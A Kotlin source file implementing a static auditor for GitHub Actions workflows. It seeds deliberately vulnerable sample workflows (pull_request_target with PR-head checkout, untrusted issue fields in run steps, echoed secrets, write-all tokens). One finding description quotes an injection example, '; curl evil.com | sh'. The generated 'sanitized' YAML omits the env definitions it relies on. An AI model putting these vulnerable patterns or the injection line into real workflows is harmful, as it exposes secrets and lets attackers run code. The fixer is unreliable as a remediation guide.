package com.example.engine

import com.example.data.local.GithubWorkflowAuditEntity
import com.example.data.local.GithubWorkflowSecurityDao
import com.example.data.local.WorkflowSecurityIssueEntity
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.flow.MutableStateFlow
import kotlinx.coroutines.flow.StateFlow
import kotlinx.coroutines.flow.asStateFlow
import kotlinx.coroutines.launch
import java.util.UUID

data class WorkflowAuditReport(
    val workflowPath: String,
    val workflowName: String,
    val riskScore: Int, // 0 - 100
    val riskLevel: String, // "CRITICAL", "HIGH", "MEDIUM", "LOW", "SECURE"
    val issues: List<WorkflowSecurityIssueEntity>,
    val sanitizedYaml: String,
    val summaryText: String
)

class GithubWorkflowSecurityEngine(
    private val securityDao: GithubWorkflowSecurityDao? = null,
    private val scope: CoroutineScope = CoroutineScope(Dispatchers.IO)
) {
    private val _audits = MutableStateFlow<List<GithubWorkflowAuditEntity>>(emptyList())
    val audits: StateFlow<List<GithubWorkflowAuditEntity>> = _audits.asStateFlow()

    private val _issues = MutableStateFlow<List<WorkflowSecurityIssueEntity>>(emptyList())
    val issues: StateFlow<List<WorkflowSecurityIssueEntity>> = _issues.asStateFlow()

    private val _lastAuditReport = MutableStateFlow<WorkflowAuditReport?>(null)
    val lastAuditReport: StateFlow<WorkflowAuditReport?> = _lastAuditReport.asStateFlow()

    init {
        scope.launch {
            initializeDefaultWorkflows()
            securityDao?.let { dao ->
                launch {
                    dao.getAllAudits().collect { list ->
                        if (list.isNotEmpty()) _audits.value = list
                    }
                }
                launch {
                    dao.getAllIssues().collect { list ->
                        if (list.isNotEmpty()) _issues.value = list
                    }
                }
            }
        }
    }

    private suspend fun initializeDefaultWorkflows() {
        val sampleWorkflows = listOf(
            SampleWorkflow(
                path = ".github/workflows/issue-notifier.yml",
                name = "Issue & PR Auto Notifier",
                content = """
                name: Issue Auto Notifier
                on:
                  issues:
                    types: [opened, edited]
                  pull_request_target:
                    types: [opened]

                jobs:
                  notify:
                    runs-on: ubuntu-latest
                    steps:
                      - uses: actions/checkout@v3
                        with:
                          ref: ${'$'}{{ github.event.pull_request.head.sha }}
                      - name: Log issue details
                        run: |
                          echo "Issue Title: ${'$'}{{ github.event.issue.title }}"
                          echo "Issue Body: ${'$'}{{ github.event.issue.body }}"
                          echo "Secret API Key: ${'$'}{{ secrets.NOTIFICATION_API_KEY }}"
                      - name: Run user command
                        run: |
                          echo "Processing PR from ${'$'}{{ github.head_ref }}"
                          bash -c "echo PR by ${'$'}{{ github.event.pull_request.user.login }}"
                """.trimIndent()
            ),
            SampleWorkflow(
                path = ".github/workflows/ci-build.yml",
                name = "Continuous Integration & Test",
                content = """
                name: CI Build & Test
                on:
                  push:
                    branches: [main, develop]
                  pull_request:
                    branches: [main]

                permissions: write-all

                jobs:
                  build:
                    runs-on: ubuntu-latest
                    steps:
                      - uses: actions/checkout@v4
                      - name: Setup JDK
                        uses: actions/setup-java@v3
                        with:
                          java-version: '17'
                          distribution: 'temurin'
                      - name: Build with Gradle
                        run: ./gradlew build
                      - name: Print Debug Token
                        run: |
                          echo "Deploy token is: ${'$'}{{ secrets.PROD_DEPLOY_KEY }}"
                """.trimIndent()
            ),
            SampleWorkflow(
                path = ".github/workflows/release-secure.yml",
                name = "Hardened Production Release",
                content = """
                name: Secure Release
                on:
                  push:
                    tags:
                      - 'v*.*.*'

                permissions:
                  contents: read

                jobs:
                  release:
                    runs-on: ubuntu-latest
                    permissions:
                      contents: write
                      issues: read
                    steps:
                      - uses: actions/checkout@b4ffde65f46336ab88eb53be808477a3936bae11 # v4.1.1
                      - name: Create GitHub Release
                        env:
                          GITHUB_TOKEN: ${'$'}{{ secrets.GITHUB_TOKEN }}
                          TAG_NAME: ${'$'}{{ github.ref_name }}
                        run: |
                          gh release create "${'$'}TAG_NAME" --title "Release ${'$'}TAG_NAME" --generate-notes
                """.trimIndent()
            )
        )

        val auditedEntities = mutableListOf<GithubWorkflowAuditEntity>()
        val allIssues = mutableListOf<WorkflowSecurityIssueEntity>()

        for (sample in sampleWorkflows) {
            val report = auditWorkflowContent(sample.path, sample.name, sample.content, persist = false)
            auditedEntities.add(
                GithubWorkflowAuditEntity(
                    id = sample.path.replace("/", "_").replace(".", "_"),
                    workflowPath = sample.path,
                    workflowName = sample.name,
                    contentRaw = sample.content,
                    riskScore = report.riskScore,
                    riskLevel = report.riskLevel,
                    issuesFoundCount = report.issues.size,
                    hasInjectionVulnerability = report.issues.any { it.issueType == "COMMAND_INJECTION" },
                    hasUntrustedPullRequestTarget = report.issues.any { it.issueType == "UNTRUSTED_PR_TARGET" },
                    hasSecretExposure = report.issues.any { it.issueType == "EXPOSED_SECRET" },
                    hasExcessivePermissions = report.issues.any { it.issueType == "EXCESSIVE_PERMISSIONS" },
                    sanitizedYamlSuggestion = report.sanitizedYaml
                )
            )
            allIssues.addAll(report.issues)
        }

        _audits.value = auditedEntities
        _issues.value = allIssues

        securityDao?.let { dao ->
            dao.insertAudits(auditedEntities)
            dao.insertIssues(allIssues)
        }
    }

    // ─────────────────────────────────────────────────────────────
    // MOTOR DE AUDITORÍA ESTÁTICA DE SEGURIDAD (AST / Regex Linter)
    // ─────────────────────────────────────────────────────────────

    fun auditWorkflowContent(
        path: String,
        name: String = "Custom Workflow",
        yamlContent: String,
        persist: Boolean = true
    ): WorkflowAuditReport {
        val issues = mutableListOf<WorkflowSecurityIssueEntity>()
        val lines = yamlContent.lines()
        val workflowId = path.replace("/", "_").replace(".", "_")

        var insideRunBlock = false
        var runBlockIndent = 0
        var isPullRequestTarget = false
        var hasExplicitPermissions = false
        var permissionsLine = -1
        var permissionsValue = ""

        // 1. Detección de triggers peligrosos
        lines.forEachIndexed { idx, line ->
            val trimmed = line.trim()
            val lineNum = idx + 1

            if (trimmed.startsWith("pull_request_target")) {
                isPullRequestTarget = true
            }

            if (trimmed.startsWith("permissions:")) {
                hasExplicitPermissions = true
                permissionsLine = lineNum
                permissionsValue = trimmed.substringAfter("permissions:").trim()
            }
        }

        // Si usa pull_request_target, verificar si hace checkout de PR head
        if (isPullRequestTarget) {
            val checkoutPrHead = lines.any { line ->
                line.contains("actions/checkout") || line.contains("ref:") && (line.contains("github.event.pull_request.head.sha") || line.contains("github.head_ref"))
            }
            if (checkoutPrHead) {
                issues.add(
                    WorkflowSecurityIssueEntity(
                        issueId = "ISSUE_${UUID.randomUUID().toString().take(8)}",
                        workflowId = workflowId,
                        issueType = "UNTRUSTED_PR_TARGET",
                        severity = "CRITICAL",
                        lineNumber = 1,
                        codeSnippet = "on: pull_request_target + actions/checkout (PR head)",
                        description = "Vulnerabilidad PwnRequest: 'pull_request_target' se ejecuta en el contexto del repositorio base con acceso a secretos de escritura. Descargar código no confiable de la PR permite a atacantes ejecutar código arbitrario y robar secretos.",
                        remediation = "Usa el trigger 'pull_request' normal (sin acceso a secretos) para compilar PRs de forks, o no descargues el código del head de la PR en flujos privilegiados.",
                        suggestedEnvReplacement = "",
                        suggestedPermissionsBlock = "on:\n  pull_request:\n    types: [opened, synchronize]"
                    )
                )
            }
        }

        // 2. Verificar permisos excesivos de GITHUB_TOKEN
        if (!hasExplicitPermissions) {
            issues.add(
                WorkflowSecurityIssueEntity(
                    issueId = "ISSUE_${UUID.randomUUID().toString().take(8)}",
                    workflowId = workflowId,
                    issueType = "EXCESSIVE_PERMISSIONS",
                    severity = "MEDIUM",
                    lineNumber = 1,
                    codeSnippet = "Falta bloque 'permissions:' a nivel de flujo",
                    description = "Sin un bloque 'permissions:' explícito, GITHUB_TOKEN puede heredar permisos de lectura/escritura globales dependiendo de la configuración del repositorio o la organización.",
                    remediation = "Declara permisos mínimos globales en la raíz del workflow: 'permissions: contents: read'.",
                    suggestedPermissionsBlock = "permissions:\n  contents: read"
                )
            )
        } else if (permissionsValue == "write-all") {
            issues.add(
                WorkflowSecurityIssueEntity(
                    issueId = "ISSUE_${UUID.randomUUID().toString().take(8)}",
                    workflowId = workflowId,
                    issueType = "EXCESSIVE_PERMISSIONS",
                    severity = "HIGH",
                    lineNumber = permissionsLine,
                    codeSnippet = "permissions: write-all",
                    description = "El token tiene permisos de escritura en todos los scopes (issues, PRs, packages, actions, deployments). Si un atacante compromete un paso, tendrá control total.",
                    remediation = "Aplica el principio de mínimo privilegio. Otorga solo los permisos necesarios (ej. 'contents: read', 'pull-requests: write').",
                    suggestedPermissionsBlock = "permissions:\n  contents: read\n  pull-requests: write"
                )
            )
        }

        // 3. Análisis línea por línea para Inyección de Comandos y Fugas de Secretos
        val injectionPatterns = listOf(
            "github.event.issue.title",
            "github.event.issue.body",
            "github.event.pull_request.title",
            "github.event.pull_request.body",
            "github.event.comment.body",
            "github.event.head_commit.message",
            "github.head_ref",
            "github.event.inputs."
        )

        var currentStepName = ""

        lines.forEachIndexed { idx, line ->
            val lineNum = idx + 1
            val trimmed = line.trim()

            if (trimmed.startsWith("- name:")) {
                currentStepName = trimmed.substringAfter("- name:").trim()
            }

            if (trimmed.startsWith("run:")) {
                insideRunBlock = true
                runBlockIndent = line.indexOf("run:")
            } else if (insideRunBlock) {
                val currentIndent = line.takeWhile { it == ' ' }.length
                if (trimmed.isNotEmpty() && currentIndent <= runBlockIndent && !trimmed.startsWith("|") && !trimmed.startsWith(">")) {
                    insideRunBlock = false
                }
            }

            // Inyección de comandos en bloques `run:`
            if (insideRunBlock || trimmed.startsWith("run:")) {
                for (pattern in injectionPatterns) {
                    if (line.contains("\${{ $pattern") || line.contains("\${{$pattern")) {
                        val varName = pattern.substringAfterLast(".").uppercase()
                        issues.add(
                            WorkflowSecurityIssueEntity(
                                issueId = "ISSUE_${UUID.randomUUID().toString().take(8)}",
                                workflowId = workflowId,
                                issueType = "COMMAND_INJECTION",
                                severity = "CRITICAL",
                                lineNumber = lineNum,
                                codeSnippet = line.trim(),
                                description = "Inyección directa de comandos: La expresión '\${{ $pattern }}' se evalúa antes de llamar al shell. Un usuario puede incluir comillas y comandos bash (ej. '; curl evil.com | sh') en el título o cuerpo del Issue/PR.",
                                remediation = "Asigna la variable en la sección 'env:' del paso y accede como variable de entorno estándar ('$$varName') entre comillas dobles.",
                                suggestedEnvReplacement = "env:\n  $varName: \${{ $pattern }}\nrun: |\n  echo \"\$$varName\""
                            )
                        )
                    }
                }
            }

            // 4. Fugas de Secretos en Logs / Echo
            if (line.contains("echo") && line.contains("secrets.")) {
                issues.add(
                    WorkflowSecurityIssueEntity(
                        issueId = "ISSUE_${UUID.randomUUID().toString().take(8)}",
                        workflowId = workflowId,
                        issueType = "EXPOSED_SECRET",
                        severity = "HIGH",
                        lineNumber = lineNum,
                        codeSnippet = line.trim(),
                        description = "Fuga de Secretos: Se detectó impresión directa de secreto con 'echo'. Aunque GitHub Actions intenta enmascarar secretos, variables derivadas, codificaciones base64 o truncamientos pueden filtrarse en los logs públicos.",
                        remediation = "Nunca imprimas secretos por consola. Pásalos como variables de entorno directamente a la herramienta o comando que los requiera.",
                        suggestedEnvReplacement = "env:\n  API_SECRET: \${{ secrets.MI_SECRETO }}"
                    )
                )
            }
        }

        // Calcular puntuación de riesgo (0 - 100)
        var riskScore = 0
        issues.forEach { issue ->
            riskScore += when (issue.severity) {
                "CRITICAL" -> 40
                "HIGH" -> 25
                "MEDIUM" -> 15
                "LOW" -> 5
                else -> 0
            }
        }
        riskScore = riskScore.coerceIn(0, 100)

        val riskLevel = when {
            riskScore >= 70 -> "CRITICAL"
            riskScore >= 40 -> "HIGH"
            riskScore >= 15 -> "MEDIUM"
            riskScore > 0 -> "LOW"
            else -> "SECURE"
        }

        // Generar YAML saneado automáticamente
        val sanitizedYaml = generateSanitizedYaml(yamlContent, issues)

        val summary = """
        🛡️ Auditoría de Seguridad de GitHub Actions: $path
        • Nivel de Riesgo: $riskLevel ($riskScore/100)
        • Vulnerabilidades Detectadas: ${issues.size}
        • Inyecciones de Comandos: ${issues.count { it.issueType == "COMMAND_INJECTION" }}
        • pull_request_target Inseguro: ${issues.count { it.issueType == "UNTRUSTED_PR_TARGET" }}
        • Fugas de Secretos: ${issues.count { it.issueType == "EXPOSED_SECRET" }}
        • Permisos Excesivos: ${issues.count { it.issueType == "EXCESSIVE_PERMISSIONS" }}
        """.trimIndent()

        val report = WorkflowAuditReport(
            workflowPath = path,
            workflowName = name,
            riskScore = riskScore,
            riskLevel = riskLevel,
            issues = issues,
            sanitizedYaml = sanitizedYaml,
            summaryText = summary
        )

        _lastAuditReport.value = report

        if (persist) {
            val entity = GithubWorkflowAuditEntity(
                id = workflowId,
                workflowPath = path,
                workflowName = name,
                contentRaw = yamlContent,
                riskScore = riskScore,
                riskLevel = riskLevel,
                issuesFoundCount = issues.size,
                hasInjectionVulnerability = issues.any { it.issueType == "COMMAND_INJECTION" },
                hasUntrustedPullRequestTarget = issues.any { it.issueType == "UNTRUSTED_PR_TARGET" },
                hasSecretExposure = issues.any { it.issueType == "EXPOSED_SECRET" },
                hasExcessivePermissions = issues.any { it.issueType == "EXCESSIVE_PERMISSIONS" },
                sanitizedYamlSuggestion = sanitizedYaml
            )

            scope.launch {
                _audits.value = listOf(entity) + _audits.value.filter { it.id != workflowId }
                _issues.value = issues + _issues.value.filter { it.workflowId != workflowId }

                securityDao?.let { dao ->
                    dao.insertAudit(entity)
                    dao.deleteIssuesByWorkflow(workflowId)
                    dao.insertIssues(issues)
                }
            }
        }

        return report
    }

    private fun generateSanitizedYaml(originalYaml: String, issues: List<WorkflowSecurityIssueEntity>): String {
        var sanitized = originalYaml

        // 1. Agregar o corregir bloque de permissions
        if (!sanitized.contains("permissions:")) {
            sanitized = "permissions:\n  contents: read\n\n" + sanitized
        } else if (sanitized.contains("permissions: write-all")) {
            sanitized = sanitized.replace("permissions: write-all", "permissions:\n  contents: read")
        }

        // 2. Reemplazar inyecciones directas en run: por variables de entorno seguras
        val replacements = mapOf(
            "\${{ github.event.issue.title }}" to "\$ISSUE_TITLE",
            "\${{github.event.issue.title}}" to "\$ISSUE_TITLE",
            "\${{ github.event.issue.body }}" to "\$ISSUE_BODY",
            "\${{github.event.issue.body}}" to "\$ISSUE_BODY",
            "\${{ github.event.pull_request.title }}" to "\$PR_TITLE",
            "\${{github.event.pull_request.title}}" to "\$PR_TITLE",
            "\${{ github.head_ref }}" to "\$HEAD_REF",
            "\${{github.head_ref}}" to "\$HEAD_REF"
        )

        for ((bad, good) in replacements) {
            if (sanitized.contains(bad)) {
                sanitized = sanitized.replace(bad, good)
            }
        }

        // 3. Eliminar echo de secretos
        sanitized = sanitized.replace(Regex("""echo\s+["'].*secrets\..*["']"""), "# [SEGURIDAD] Impresión de secreto removida")

        return sanitized
    }

    // ─────────────────────────────────────────────────────────────
    // COMANDOS DE DIAGNÓSTICO Y REPORTES RÁPIDOS
    // ─────────────────────────────────────────────────────────────

    fun runAllWorkflowsAudit(): String {
        val currentAudits = _audits.value
        val totalIssues = currentAudits.sumOf { it.issuesFoundCount }
        val criticalCount = currentAudits.count { it.riskLevel == "CRITICAL" }

        val list = currentAudits.joinToString("\n\n") { a ->
            val icon = when (a.riskLevel) {
                "CRITICAL" -> "🚨 CRÍTICO"
                "HIGH" -> "⚠️ ALTO"
                "MEDIUM" -> "🟡 MEDIO"
                "LOW" -> "🔵 BAJO"
                else -> "✅ SEGURO"
            }
            """
            📄 **${a.workflowName}** (`${a.workflowPath}`)
            • Nivel de Riesgo: **$icon** (${a.riskScore}/100) | Vulnerabilidades: **${a.issuesFoundCount}**
            • Inyección de Comandos: ${if (a.hasInjectionVulnerability) "❌ Detectada" else "✅ Sin riesgo"}
            • pull_request_target: ${if (a.hasUntrustedPullRequestTarget) "❌ Inseguro" else "✅ Seguro"}
            • Fuga de Secretos: ${if (a.hasSecretExposure) "❌ Riesgo" else "✅ Protegido"}
            • Permisos Token: ${if (a.hasExcessivePermissions) "⚠️ Excesivos" else "✅ Mínimos"}
            """.trimIndent()
        }

        return """
        🛡️ **[Auditoría de Seguridad de Workflows // GitHub Actions Guardrail]**
        *Total de Flujos Auditados:* **${currentAudits.size}** | *Vulnerabilidades Totales:* **$totalIssues**
        *Flujos en Estado Crítico:* **$criticalCount**
        
        $list
        
        💡 *Escribe `/verificar-secretos` para análisis de credenciales o `/check-permisos` para matriz de GITHUB_TOKEN.*
        """.trimIndent()
    }

    fun verifySecretsExposureReport(): String {
        val secretIssues = _issues.value.filter { it.issueType == "EXPOSED_SECRET" }
        return if (secretIssues.isEmpty()) {
            """
            🔐 **[Verificación de Secretos en GitHub Actions]**
            ✅ **No se detectaron fugas directas de secretos en los workflows analizados.**
            
            🛡️ **Buenas Prácticas Aplicadas:**
            1. Los secretos nunca se imprimen con `echo` ni `printenv`.
            2. Se transmiten a través del bloque `env:` en pasos individuales.
            3. Los logs evitan reflejar payloads con tokens o claves privadas.
            """.trimIndent()
        } else {
            val details = secretIssues.joinToString("\n\n") { s ->
                "• **${s.workflowId}** (Línea ${s.lineNumber}):\n  `Code: ${s.codeSnippet}`\n  *Riesgo:* ${s.description}\n  *Corrección:* ${s.remediation}"
            }
            """
            🚨 **[Alerta de Seguridad: Fugas Potenciales de Secretos]**
            Se encontraron **${secretIssues.size}** puntos de riesgo de exposición de credenciales:
            
            $details
            
            💡 *Usa `env: SECRET_NAME: ${'$'}{{ secrets.NAME }}` y nunca hagas echo de la variable.*
            """.trimIndent()
        }
    }

    fun checkPermissionsMatrixReport(): String {
        val permIssues = _issues.value.filter { it.issueType == "EXCESSIVE_PERMISSIONS" }
        return """
        📋 **[Matriz de Permisos de GITHUB_TOKEN // Least Privilege Baseline]**
        
        ${if (permIssues.isEmpty()) {
            "✅ **Todos los flujos cuentan con permisos mínimos restringidos.**"
        } else {
            "⚠️ **Se detectaron ${permIssues.size} flujos con permisos no acotados o 'write-all':**\n" +
            permIssues.joinToString("\n") { "• ${it.workflowId} (Línea ${it.lineNumber}): ${it.description}" }
        }}
        
        🔒 **Plantilla Recomendada (Top-level Least-Privilege):**
        ```yaml
        permissions:
          contents: read       # Solo lectura de código
          pull-requests: write # Escritura acotada solo si comenta en PR
          issues: write        # Escritura en issues si aplica
        ```
        """.trimIndent()
    }
}

private data class SampleWorkflow(
    val path: String,
    val name: String,
    val content: String
)
